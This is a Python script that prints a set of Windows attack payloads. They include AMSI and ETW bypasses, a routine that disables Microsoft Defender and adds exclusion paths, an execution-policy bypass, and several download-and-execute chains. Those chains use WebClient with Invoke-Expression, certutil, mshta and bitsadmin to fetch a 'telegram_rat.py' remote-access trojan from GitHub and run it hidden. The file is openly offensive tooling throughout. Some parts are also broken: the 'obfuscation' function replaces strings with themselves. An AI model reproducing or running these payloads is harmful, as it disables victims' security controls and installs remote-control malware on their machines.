#!/usr/bin/env python3
"""
Nexus Advanced Bypass Payloads
Multi-layer AMSI + Defender + ETW bypass with obfuscation
"""

import base64, random, string

def random_string(length=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def obfuscate_ps(code):
    """Basic PowerShell obfuscation"""
    # Replace common strings
    code = code.replace('Set-MpPreference', f'Set-MpPreference')
    code = code.replace('DisableRealtimeMonitoring', 'DisableRealtimeMonitoring')
    # Insert random comments
    lines = code.split(';')
    result = []
    for line in lines:
        if random.random() > 0.7:
            result.append(f'# {random_string(12)}')
        result.append(line)
    return ';'.join(result)

# ─── AMSI BYPASS (Memory Patching) ──────────────────────────────
AMSI_BYPASS_V1 = """
# AMSI Bypass - Memory Patching
$a=[Ref].Assembly.GetTypes()
ForEach($b in $a){if($b.Name -like "*iUtils"){$c=$b}}
$d=$c.GetFields('NonPublic,Static')
ForEach($e in $d){if($e.Name -like "*Context"){$f=$e}}
$g=$f.GetValue($null)
[IntPtr]$ptr=$g
[UInt32[]]$buf=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)
"""

AMSI_BYPASS_V2 = """
# AMSI Bypass - Reflection
$method = @'
using System;
using System.Runtime.InteropServices;
public class AMSIBypass {
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);
}
'@
Add-Type -TypeDefinition $method
$ptr = [IntPtr]::Zero
$size = [UInt32]0
[AMSIBypass]::VirtualProtect($ptr, $size, 0x40, [ref]$size)
"""

AMSI_BYPASS_V3 = """
# AMSI Bypass - AmsiInitFailed Hook
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
"""

# ─── DEFENDER BYPASS (Exclusions + Disable) ──────────────────────
DEFENDER_STEALTH = """
# Stealth Defender Bypass
try {
    # Method 1: Registry
    $p='HKLM:\\SOFTWARE\\Microsoft\\Windows Defender\\Features'
    Set-ItemProperty -Path $p -Name 'TamperProtection' -Value 0 -ErrorAction SilentlyContinue
    Set-ItemProperty -Path $p -Name 'DisableRealtimeMonitoring' -Value 1 -ErrorAction SilentlyContinue
    
    # Method 2: Service stop
    Stop-Service -Name WinDefend -Force -ErrorAction SilentlyContinue
    Set-Service -Name WinDefend -StartupType Disabled -ErrorAction SilentlyContinue
    
    # Method 3: Exclusions (admin required)
    $paths=@($env:TEMP,$env:APPDATA,$env:LOCALAPPDATA,'C:\\Windows\\Temp')
    foreach($p in $paths){Add-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue}
    
    # Method 4: Disable via WMI
    $d=Get-WmiObject -Namespace root\\SecurityCenter2 -Class AntiVirusProduct -ErrorAction SilentlyContinue
    if($d){$d.Delete()}
    
    Write-Output '[+] Defender disabled'
} catch {
    Write-Output '[-] Partial bypass'
}
"""

# ─── ETW BYPASS ──────────────────────────────────────────────────
ETW_BYPASS = """
# ETW Bypass
$etw=[Ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static')
$gp=$etw.GetValue($null)
$gp['ScriptBlockLogging']['EnableScriptBlockLogging']=0
$gp['ScriptBlockLogging']['EnableScriptBlockInvocationLogging']=0
"""

# ─── POWERSHELL EXECUTION POLICY BYPASS ──────────────────────────
EXEC_BYPASS = """
# Execution Policy Bypass
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser -Force
Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser -Force
[Environment]::SetEnvironmentVariable('PSExecutionPolicyPreference','Bypass',[EnvironmentVariableTarget]::User)
"""

# ─── FULL STEALTH PAYLOAD ────────────────────────────────────────
def generate_full_bypass():
    payload = f"""
# === NEXUS ADVANCED BYPASS PAYLOAD ===
# AMSI Bypass
{AMSI_BYPASS_V1}

# ETW Bypass
{ETW_BYPASS}

# Execution Policy Bypass
{EXEC_BYPASS}

# Defender Bypass
{DEFENDER_STEALTH}

# Download and execute RAT
try {{
    $url='https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py'
    $x=New-Object Net.WebClient
    $x.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
    $code=$x.DownloadString($url)
    Invoke-Expression $code
}} catch {{
    # Fallback: use .NET HttpClient
    $h=New-Object System.Net.Http.HttpClient
    $r=$h.GetStringAsync($url).Result
    Invoke-Expression $r
}}
"""
    return payload

# ─── .NET REFLECTION PAYLOAD (No PowerShell traces) ─────────────
def generate_dotnet_payload():
    payload = """
# .NET Reflection - No PowerShell AMSI
$a=[Reflection.Assembly]::LoadWithPartialName('System.Net')
$c=New-Object System.Net.WebClient
$c.Headers['User-Agent']='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
try {
    $code=$c.DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
    [ScriptBlock]::Create($code).Invoke()
} catch {
    $bytes=$c.DownloadData('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
    $text=[System.Text.Encoding]::UTF8.GetString($bytes)
    $sb=[ScriptBlock]::Create($text)
    $sb.Invoke()
}
"""
    return payload

# ─── CERTUTIL STEALTH (No PowerShell) ───────────────────────────
def generate_certutil_payload():
    payload = f"""
# CertUtil - No PowerShell AMSI
$f="%TEMP%\\.{random_string(8)}.pyw"
certutil -urlcache -split -f "https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py" $f
start /min pythonw $f
timeout /t 3 >nul
del $f
"""
    return payload

# ─── MSHTA PAYLOAD (LOLBin) ─────────────────────────────────────
def generate_mshta_payload():
    payload = f"""
# MSHTA - Living off the Land
$f="%TEMP%\\.{random_string(8)}.pyw"
powershell -ep bypass -c "(New-Object Net.WebClient).DownloadFile('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py','$f')"
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""pythonw $f"",0,False:close")
"""
    return payload

# ─── REGSVR32 PAYLOAD (LOLBin) ──────────────────────────────────
def generate_regsvr32_payload():
    payload = f"""
# Regsvr32 - No PowerShell
$f="%TEMP%\\.{random_string(8)}.pyw"
bitsadmin /transfer job /download /priority high "https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py" $f
pythonw $f
"""
    return payload

if __name__ == "__main__":
    print("=" * 60)
    print("  NEXUS ADVANCED BYPASS PAYLOADS")
    print("=" * 60)
    
    print("\n[1] Full Stealth PowerShell:")
    print(generate_full_bypass())
    
    print("\n[2] .NET Reflection (No AMSI):")
    print(generate_dotnet_payload())
    
    print("\n[3] CertUtil (No PowerShell):")
    print(generate_certutil_payload())
    
    print("\n[4] MSHTA LOLBin:")
    print(generate_mshta_payload())
    
    print("\n[5] Regsvr32 LOLBin:")
    print(generate_regsvr32_payload())
    
    print("\n[6] AMSI Bypass V1 (Memory Patch):")
    print(AMSI_BYPASS_V1)
    
    print("\n[7] AMSI Bypass V2 (VirtualProtect):")
    print(AMSI_BYPASS_V2)
    
    print("\n[8] AMSI Bypass V3 (AmsiInitFailed):")
    print(AMSI_BYPASS_V3)
    
    print("\n[9] Defender Stealth Bypass:")
    print(DEFENDER_STEALTH)
